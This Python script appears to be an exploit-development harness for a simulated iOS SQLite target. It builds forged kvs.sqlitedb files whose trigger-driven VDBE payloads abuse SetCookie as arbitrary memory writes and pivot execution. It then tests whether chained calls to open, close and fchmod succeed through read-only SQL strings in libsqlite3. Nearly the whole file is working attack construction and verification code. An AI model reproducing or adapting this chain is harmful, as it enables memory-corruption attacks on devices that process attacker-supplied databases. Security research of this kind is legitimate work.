#!/usr/bin/env python3
"""exp_ro.py - ro-trig2-lab (lab only, Linux x86_64, SQLite 3.54.0, XZone sim).

Question: in the 2nd execution point of Design B (READWRITE copy of kvs.sqlitedb,
inside the DELETE trigger on the forged `trg_del`), can a read-only SQL string
already present in libsqlite3 27.3 __TEXT.__cstring (lab: `static const char`
in sim_trig.c, candidates from agents/vdbe-rop/dsc_sql_strings.txt) serve as
OP_SqlExec's p4 AND as the open() path, so that the real-R fd chain costs no
text dwords (17 dwords = 20 opcodes iOS, 21 with the [A0-0x30] guard) ?

  part `cat`   ro_00..ro_11 : payload SqlExec(p4=ro string) + Halt p1=0 ;
               rc of OP_SqlExec at each of the 5 passes, xSqllog hook count,
               plugin rc (DELETE ...; vacuum;), copy state.
  part `chain` full real-R chain (pivot P1=0 + 9 SetCookie + SqlExec(p4=ro) +
               Halt p1=11 p2=2) with a ro string as SQL and path: fd captured,
               close(fd) / fchmod(fd, S(C)&07777), file named after the string
               created in $WORK; 5 repeats; guard variant; 2 negative controls.

Usage: python3 exp_ro.py [all|cat|chain|ro_01 ...]
"""
import itertools
import json
import os
import re
import shutil
import stat
import struct
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import gen_kvs, gen_pw, mkprog  # noqa: E402

WORK = os.environ.get('WORK', '/tmp/ro-trig2-lab')
SIM = os.path.join(WORK, 'sim_rotrig')
SIMB = os.path.join(WORK, 'sim_rotrig_brk')
LOGS = os.path.join(HERE, 'logs')
PLUGIN_SQL = ("delete from kvs_value where domain not in ('com.apple.itunesstored', "
              "'com.apple.mobile.iTunes.store'); vacuum;")
TRIG = ("CREATE TRIGGER trg_del AFTER DELETE ON kvs_value BEGIN "
        "INSERT INTO trg_out SELECT count(*) FROM n CROSS JOIN ty('a*') AS y "
        "CROSS JOIN tx('c0 : a') AS x; END")

# same order as nb_ro_0..nb_ro_11 in sim_trig.c
RO_STR = [
    "PRAGMA table_list",
    "PRAGMA user_version",
    "PRAGMA page_count",
    "PRAGMA schema_version",
    "SELECT 1 FROM sqlite_master LIMIT 1",
    "PRAGMA database_list",
    "PRAGMA main.cache_size",
    "PRAGMA integrity_check",
    "PRAGMA foreign_keys=OFF;",
    "PRAGMA journal_mode=DELETE",
    "PRAGMA main.journal_mode",
    "PRAGMA main.cache_spill",
]
# Default ro strings used by the chain cases (overridden once `cat` has run).
CHAIN_RO = [0, 1]


def bswap32(v):
    return int.from_bytes((v & 0xffffffff).to_bytes(4, 'big'), 'little')


def sym(name, sim):
    out = subprocess.run(['nm', sim], capture_output=True, text=True).stdout
    for l in out.splitlines():
        p = l.split()
        if len(p) == 3 and p[2] == name:
            return int(p[0], 16)
    raise SystemExit('%s not found in %s' % (name, sim))


def probe(sim):
    p = subprocess.run([sim, 'probe'], capture_output=True, text=True, timeout=30)
    assert p.returncode == 0, p.stderr
    d = {}
    for tok in p.stdout.split():
        if '=' in tok:
            k, v = tok.split('=', 1)
            d[k] = int(v, 16)
    return d


# ------------------------------------------------------------------ payloads
def ops_sql(addr):
    return [mkprog.op('SqlExec', p1=1, p2=0, p3=0, p4type=mkprog.P4_STATIC, p4=addr),
            mkprog.op('Halt')]


def ops_chain(pa, fn2, roaddr, guard=False, no_xlog=False, no_sqllog=False):
    """Real-R fd chain in the 2nd time (P1=0 main pivot P2=301): 1 pivot +
    9 SetCookie dwords (lab 32-bit) + SqlExec(p4=roaddr) + Halt p1=11 p2=2.
    No SQL text dword is written: p4 and [A0+0x20] (path) point to the
    read-only string.  iOS: 17 dwords (pointers 64-bit) -> 20 opcodes (21 with
    the guard [A0-0x30]=0xffffffff that skips T's close(0))."""
    T = pa['XLOG']; A0 = pa['A0']; P = A0 - 0x48
    writes = []
    if guard:
        writes.append((A0 - 0x30, 0xffffffff))
    if not no_sqllog:
        writes.append((pa['XSQLLOG'], pa['DISPRREAL']))
    writes += [
        (pa['PSQLLOGARG'], A0),
        (A0 + 0x10, pa['DISPC']),
        (A0 + 0x20, roaddr),
        (A0 + 0x28, pa['OPEN2']),
        (A0 + 0x30, 0x242),
        (pa['PLOGARG'], P),
        (pa['MUNMAPSLOT'], fn2),
    ]
    if not no_xlog and not no_sqllog:
        writes.append((T, pa['UNIXCLOSE']))
    ops = [mkprog.op('SetCookie', p1=0, p2=301, p3=bswap32((T - 36) & 0xffffffff))]
    for D, val in writes:
        assert (D - T) % 4 == 0, (hex(D), hex(T))
        idx = (D - T) // 4
        assert -0x80000000 <= idx <= 0x7fffffff, (hex(D), idx)
        ops.append(mkprog.op('SetCookie', p1=0, p2=idx, p3=bswap32(val)))
    ops.append(mkprog.op('SqlExec', p1=1, p2=0, p3=0, p4type=mkprog.P4_STATIC, p4=roaddr))
    ops.append(mkprog.op('Halt', p1=11, p2=2))
    return ops


# ------------------------------------------------------------------ sim runs
def run_sim(args, errfile, env_extra=None, sim=None):
    env = dict(os.environ)
    env.pop('NB_DBG', None)
    if env_extra:
        env.update(env_extra)
    with open(errfile, 'w') as ef:
        return subprocess.run([sim or SIM] + args, stdout=subprocess.PIPE, stderr=ef,
                              text=True, env=env, timeout=300, cwd=WORK)


RE_SQLEXEC = re.compile(r'^NBSQLEXEC depth=(\d+) rc=(-?\d+) ext=(-?\d+) err=(.*?) sql=(.*)$')
RE_PLUGIN_RC = re.compile(r'reopen_rw: sqlite3_exec\(.*\) rc=(-?\d+) extended=(-?\d+) err=(.*)$')


def parse_err(errfile):
    d = {'sqlexec': [], 'setcookie': [], 'sqllog': [], 'xlog': [], 'segv': [], 'pivot': [],
         'sqllog_trace': [], 'R': [], 'Rret': [], 'C': [], 'open2': [], 'close': [], 'chmod': [],
         'ftrunc': [], 'unixclose': [], 'call': [], 'tsum': []}
    with open(errfile, errors='replace') as f:
        for line in f:
            line = line.rstrip('\n')
            if line.startswith('NBSQLEXEC'):
                m = RE_SQLEXEC.match(line)
                if m:
                    d['sqlexec'].append({'depth': int(m.group(1)), 'rc': int(m.group(2)),
                                         'ext': int(m.group(3)), 'err': m.group(4),
                                         'sql': m.group(5)})
            elif line.startswith('NBSETCOOKIE'):
                d['setcookie'].append(line)
            elif line.startswith('NBSQL_HOOK'):
                d['sqllog'].append(line)
            elif line.startswith('NBXLOG_TARGET'):
                d['xlog'].append(line)
            elif line.startswith('NBSEGV '):
                d['segv'].append(line)
            elif line.startswith('XZ_PIVOT_VALUE') or line.startswith('XZ_PIVOT_AFTER_SEGV'):
                d['pivot'].append(line)
            elif line.startswith('NBRR_R '):
                d['R'].append(line)
            elif line.startswith('NBRR_R_RET'):
                d['Rret'].append(line)
            elif line.startswith('NBRR_C '):
                d['C'].append(line)
            elif line.startswith('NBFC_OPEN2'):
                d['open2'].append(line)
            elif line.startswith('NBFC_CLOSE'):
                d['close'].append(line)
            elif line.startswith('NBFC_FCHMOD'):
                d['chmod'].append(line)
            elif line.startswith('NBFC_FTRUNC'):
                d['ftrunc'].append(line)
            elif line.startswith('NBXSC_UNIXCLOSE'):
                d['unixclose'].append(line)
            elif line.startswith('NBXSC_CALL'):
                d['call'].append(line)
            elif line.startswith('NBTR_SUMMARY'):
                d['tsum'].append(line)
    return d


def inspect_db(path):
    import sqlite3
    d = {'ok': False}
    try:
        c = sqlite3.connect(path)
        d['has_trigger'] = any(r[0] == 'trg_del' for r in c.execute(
            "select name from sqlite_schema where type='trigger'"))
        try:
            d['trg_out'] = [list(r) for r in c.execute('select * from trg_out').fetchall()]
        except Exception as e:
            d['trg_out'] = 'ERR:%s' % e
        try:
            d['kvs'] = [list(r) for r in c.execute('select domain,key from kvs_value order by key').fetchall()]
        except Exception as e:
            d['kvs'] = 'ERR:%s' % e
        try:
            d['user_version'] = c.execute('pragma user_version').fetchone()[0]
        except Exception as e:
            d['user_version'] = 'ERR:%s' % e
        c.close()
        d['ok'] = True
    except Exception as e:
        d['err'] = '%s: %s' % (type(e).__name__, e)
    return d


def clean_files():
    names = ['x.db', 'x.db-journal', 'x.db-wal', 'sql.bin'] + RO_STR
    for n in names:
        try:
            os.remove(os.path.join(WORK, n))
        except (FileNotFoundError, IsADirectoryError):
            pass


def case(name, ops, sim=None, reopen_env=None, sqlstr=None):
    os.makedirs(LOGS, exist_ok=True)
    clean_files()
    pay = mkprog.make_payload(ops)
    okfr, est, _ = mkprog.check_framing(pay)
    db = os.path.join(WORK, name + '.db')
    outdb = os.path.join(WORK, 'o' + name + '.db')
    rw = os.path.join(WORK, 'r' + name + '.db')
    gen_kvs.build(db, pay, 42, 1016, trap='none', trigger_sql=TRIG)
    envx = {}
    if sqlstr is not None:
        open(os.path.join(WORK, 'sql.bin'), 'wb').write(sqlstr.encode() + b'\x00')
        envx['XZ_FAKE_FILE'] = os.path.join(WORK, 'sql.bin')
    err1 = os.path.join(WORK, name + '.run.err')
    p1 = run_sim(['run', db, outdb], err1, envx, sim=sim)
    res = {'name': name, 'framing': okfr, 'run_rc': p1.returncode,
           'copy': os.path.exists(outdb), 'ops_n': len(ops), 'est': est}
    if not res['copy']:
        res['reopen'] = None
        return res
    shutil.copy(outdb, rw)
    envr = dict(envx)
    envr.update(reopen_env or {})
    envr.setdefault('NB_DBG', 'count')
    err2 = os.path.join(WORK, name + '.reopen.err')
    p2 = run_sim(['reopen', rw, PLUGIN_SQL], err2, envr, sim=sim)
    res['reopen_exit'] = p2.returncode
    res['reopen_out'] = p2.stdout.strip()
    m = RE_PLUGIN_RC.search(p2.stdout)
    res['plugin_rc'] = int(m.group(1)) if m else None
    res['plugin_err'] = m.group(3) if m else None
    res['parsed'] = parse_err(err2)
    res['db'] = inspect_db(rw)
    res['rw'] = rw
    return res


def cleanup(res, keep_rw=False):
    if not keep_rw:
        for f in (res.get('rw'), os.path.join(WORK, res['name'] + '.db'),
                  os.path.join(WORK, 'o' + res['name'] + '.db')):
            try:
                os.remove(f)
            except (FileNotFoundError, TypeError):
                pass


# ------------------------------------------------------------------ part cat
def part_cat(sel=None):
    pa = probe(SIM)
    out = []
    for i, txt in enumerate(RO_STR):
        nm = 'cat_%02d' % i
        if sel and nm not in sel:
            continue
        roaddr = pa['RO%d' % i]
        r = case(nm, ops_sql(roaddr), reopen_env={'NB_SQLEXEC': '1', 'TRIG_HOOKS': '1'})
        pr = r.get('parsed', {})
        se = pr.get('sqlexec', [])
        db = r.get('db', {})
        hooks = sum(1 for l in pr.get('sqllog', []) if txt in l)
        rcs = sorted(set(x['rc'] for x in se))
        errs = sorted(set((x['err'] or '') for x in se))
        good = (r.get('framing') and len(se) >= 1 and rcs == [0] and r.get('plugin_rc') == 0
                and db.get('has_trigger') and db.get('trg_out') == [[381], [381]]
                and isinstance(db.get('kvs'), list) and len(db.get('kvs')) == 2 and hooks >= 1)
        r['ro_txt'] = txt; r['ro_idx'] = i
        r['cat'] = {'sqlexec_n': len(se), 'rcs': rcs, 'errs': errs, 'hooks': hooks,
                    'plugin_rc': r.get('plugin_rc'), 'trg_out': db.get('trg_out'),
                    'kvs_n': len(db.get('kvs')) if isinstance(db.get('kvs'), list) else db.get('kvs'),
                    'uv': db.get('user_version'), 'good': bool(good)}
        print('== %-8s ro=%d %-38s framing=%s n=%d rc=%s err=%s hooks=%d plugin_rc=%s trg_out=%s uv=%s %s'
              % (nm, i, txt, r.get('framing'), len(se), rcs, errs, hooks, r.get('plugin_rc'),
                 db.get('trg_out'), db.get('user_version'), 'OK' if good else 'KO'))
        if len(se) > 1 or (se and (se[0]['err'] or se[0]['rc'])):
            for x in se[:3]:
                print('      sqlexec rc=%d err=%s' % (x['rc'], x['err'][:80]))
        cleanup(r)
        out.append(r)
    return out


# ------------------------------------------------------------------ part chain
def chain_case(nm, pa, i, kind, sim=SIMB):
    txt = RO_STR[i]
    roaddr = pa['RO%d' % i]
    guard = kind == 'close_guard'
    fn2 = pa['FCHMOD'] if kind == 'fchmod' else pa['CLOSE']
    ops = ops_chain(pa, fn2, roaddr, guard=guard, no_xlog=(kind == 'noxlog'),
                    no_sqllog=(kind == 'nosqllog'))
    r = case(nm, ops, sim=sim, reopen_env={'NB_SQLEXEC': '1'})
    f = os.path.join(WORK, txt)
    r['file_exists'] = os.path.exists(f)
    r['file_size'] = os.path.getsize(f) if r['file_exists'] else None
    r['file_mode'] = stat.S_IMODE(os.stat(f).st_mode) if r['file_exists'] else None
    pr = r.get('parsed', {})
    R = len(pr.get('R', [])); C = len(pr.get('C', [])); op2 = len(pr.get('open2', []))
    fdcap = any('stored [p+0x20]=0x000000000000000' in l for l in pr.get('Rret', []))
    cl = len(pr.get('close', [])); ch = len(pr.get('chmod', []))
    uc = len(pr.get('unixclose', [])); calls = len(pr.get('call', []))
    segv = len(pr.get('segv', []))
    skipped = any('close skipped' in l for l in pr.get('unixclose', []))
    se_rcs = sorted(set(x['rc'] for x in pr.get('sqlexec', [])))
    r['chain'] = {'R': R, 'C': C, 'open2': op2, 'fdcap': fdcap, 'close': cl, 'chmod': ch,
                  'unixclose': uc, 'calls': calls, 'segv': segv, 'skipped0': skipped,
                  'ops_n': len(ops), 'ro_idx': i, 'ro': txt, 'kind': kind, 'sqlexec_rcs': se_rcs}
    if kind in ('close', 'close_guard', 'trial'):
        ok = (r['framing'] and se_rcs == [0] and R >= 1 and C >= 1 and op2 >= 1 and fdcap
              and cl >= 1 and r['file_exists'] and r['file_size'] == 0)
        if kind == 'close_guard':
            ok = ok and skipped
    elif kind == 'fchmod':
        ok = (r['framing'] and se_rcs == [0] and R >= 1 and C >= 1 and op2 >= 1 and fdcap
              and ch >= 1 and r['file_exists'] and r['file_mode'] is not None
              and (r['file_mode'] & 0o777) == (pa['DISPC'] & 0o777))
    elif kind == 'noxlog':
        ok = (r['framing'] and R >= 1 and C >= 1 and op2 >= 1 and fdcap and cl == 0 and ch == 0
              and r['file_exists'] and r['file_size'] == 0)
    elif kind == 'nosqllog':
        ok = (r['framing'] and R == 0 and C == 0 and op2 == 0 and cl == 0 and uc == 0)
    else:
        ok = False
    r['ok'] = bool(ok)
    r['pa'] = {'DISPC': pa['DISPC'], 'CLOSE': pa['CLOSE'], 'FCHMOD': pa['FCHMOD']}
    return r


def show_chain(r):
    c = r.get('chain', {})
    print('== %-26s framing=%s ops=%d ro="%s" exit=%s plugin_rc=%s file=%s size=%s mode=%s'
          % (r['name'], r.get('framing'), c.get('ops_n'), c.get('ro'), r.get('reopen_exit'),
             r.get('plugin_rc'), r.get('file_exists'), r.get('file_size'),
             oct(r['file_mode']) if r.get('file_mode') is not None else None))
    print('   chain: sqlexec_rc=%s R=%d C=%d open2=%d fd_cap=%s close=%d fchmod=%d unixclose=%d'
          ' calls=%d skipped0=%s segv=%d %s'
          % (c.get('sqlexec_rcs'), c.get('R', 0), c.get('C', 0), c.get('open2', 0), c.get('fdcap'),
             c.get('close', 0), c.get('chmod', 0), c.get('unixclose', 0), c.get('calls', 0),
             c.get('skipped0'), c.get('segv', 0), 'PASS' if r.get('ok') else 'FAIL'))
    pr = r.get('parsed', {})
    for key in ('open2', 'close', 'chmod'):
        if pr.get(key):
            print('   ' + pr[key][0][:200])
    if pr.get('tsum'):
        print('   ' + pr['tsum'][-1][:220])


def part_trial(sel=None):
    """Try chain_close with each catalogue-good ro string: which statements
    still succeed when the P1=0 pivot has redirected main page-1 aData ?"""
    pa = probe(SIMB)
    out = []
    for i, txt in enumerate(RO_STR):
        nm = 'trial_ro%02d' % i
        if sel and nm not in sel:
            continue
        r = chain_case(nm, pa, i, 'trial')
        r['ro_idx'] = i; r['ro_txt'] = txt
        show_chain(r)
        cleanup(r)
        out.append(r)
    return out


def part_chain(sel=None, ro_idxs=None):
    out = []
    pa = probe(SIMB)
    i0, i1 = (ro_idxs or CHAIN_RO)
    cases = [('chain_close_ro%d' % i0, i0, 'close'),
             ('chain_fchmod_ro%d' % i1, i1, 'fchmod'),
             ('chain_close_ro%d_guard' % i0, i0, 'close_guard'),
             ('ctrl_noxlog', i0, 'noxlog'), ('ctrl_nosqllog', i0, 'nosqllog')]
    for k in range(5):
        cases.append(('chain_close_ro%d_r%d' % (i0, k), i0, 'close'))
    for nm, i, kind in cases:
        if sel and nm not in sel and not nm.startswith(('chain_close_ro%d_r' % i0,)):
            continue
        if sel and nm.startswith('chain_close_ro%d_r' % i0) and nm not in sel:
            continue
        r = chain_case(nm, pa, i, kind)
        show_chain(r)
        cleanup(r)
        out.append(r)
    return out


# ------------------------------------------------------------------ main
def compact(r):
    pr = r.get('parsed', {})
    return {
        'name': r['name'], 'framing': r.get('framing'), 'run_rc': r.get('run_rc'),
        'copy': r.get('copy'), 'plugin_rc': r.get('plugin_rc'), 'plugin_err': r.get('plugin_err'),
        'reopen_exit': r.get('reopen_exit'), 'ops_n': r.get('ops_n'),
        'file_exists': r.get('file_exists'), 'file_size': r.get('file_size'),
        'file_mode': r.get('file_mode'), 'cat': r.get('cat'), 'chain': r.get('chain'),
        'ok': r.get('ok'),
        'sqlexec': pr.get('sqlexec', [])[:6],
        'counts': {k: len(pr.get(k, [])) for k in ('R', 'Rret', 'C', 'open2', 'close', 'chmod',
                                                   'ftrunc', 'unixclose', 'call', 'sqllog', 'xlog',
                                                   'segv', 'setcookie')},
        'tsum': pr.get('tsum', [])[-1:],
    }


def main(argv):
    os.makedirs(LOGS, exist_ok=True)
    what = argv[1:] or ['all']
    do_all = 'all' in what
    res = []
    cat = []
    if do_all or 'cat' in what or any(x.startswith('cat_') for x in what):
        sel_cat = None if (do_all or 'cat' in what) else [x for x in what if x.startswith('cat_')]
        cat = part_cat(sel_cat)
    good_idxs = [r['ro_idx'] for r in cat if r.get('cat', {}).get('good')]
    trial = []
    if do_all or 'trial' in what or any(x.startswith('trial_') for x in what):
        sel_tr = None if (do_all or 'trial' in what) else [x for x in what if x.startswith('trial_')]
        trial = part_trial(sel_tr)
    good_chain = [r['ro_idx'] for r in trial if r.get('ok')]
    ro_idxs = None
    if len(good_chain) >= 2:
        ro_idxs = good_chain[:2]
    elif len(good_chain) == 1:
        ro_idxs = [good_chain[0], good_chain[0]]
    elif good_idxs:
        ro_idxs = good_idxs[:2]
    chain = []
    sel_chain = any(x.startswith(('chain_', 'ctrl_')) for x in what)
    if do_all or 'chain' in what or sel_chain:
        sel_ch = None if (do_all or 'chain' in what) else \
            [x for x in what if x.startswith(('chain_', 'ctrl_'))]
        if sel_ch is not None and not sel_ch:
            sel_ch = None
        chain = part_chain(sel_ch, ro_idxs=ro_idxs)
    tag = 'all' if do_all else 'part'
    with open(os.path.join(LOGS, 'exp_ro_%s.jsonl' % tag), 'w') as f:
        for r in cat + trial + chain:
            f.write(json.dumps(compact(r), default=str) + '\n')
    lines = []
    allok = True
    for r in chain:
        ok = r.get('ok', False)
        allok = allok and ok
        lines.append('%-26s %s' % (r['name'], 'PASS' if ok else 'FAIL'))
    ncat_ok = sum(1 for r in cat if r.get('cat', {}).get('good'))
    ntr_ok = sum(1 for r in trial if r.get('ok'))
    if cat:
        allok = allok and ncat_ok >= 1
        lines.append('CAT good=%d/%d' % (ncat_ok, len(cat)))
    if trial:
        allok = allok and ntr_ok >= 1
        lines.append('TRIAL chain-ok ro strings=%d/%d idx=%s' % (ntr_ok, len(trial), good_chain))
    if chain:
        nch = sum(1 for r in chain if r.get('ok'))
        lines.append('CHAIN %d/%d PASS' % (nch, len(chain)))
    summ = 'VERDICTS chain %d/%d PASS ; CAT %d/%d good ; TRIAL %d/%d good' % (
        sum(1 for r in chain if r.get('ok')), len(chain), ncat_ok, len(cat), ntr_ok, len(trial))
    print(summ)
    with open(os.path.join(LOGS, 'verdicts_%s.txt' % tag), 'w') as f:
        f.write('\n'.join(lines) + '\n' + summ + '\n')
    print('DONE %d cases' % (len(cat) + len(trial) + len(chain)))
    return 0 if allok else 1


if __name__ == '__main__':
    sys.exit(main(sys.argv))
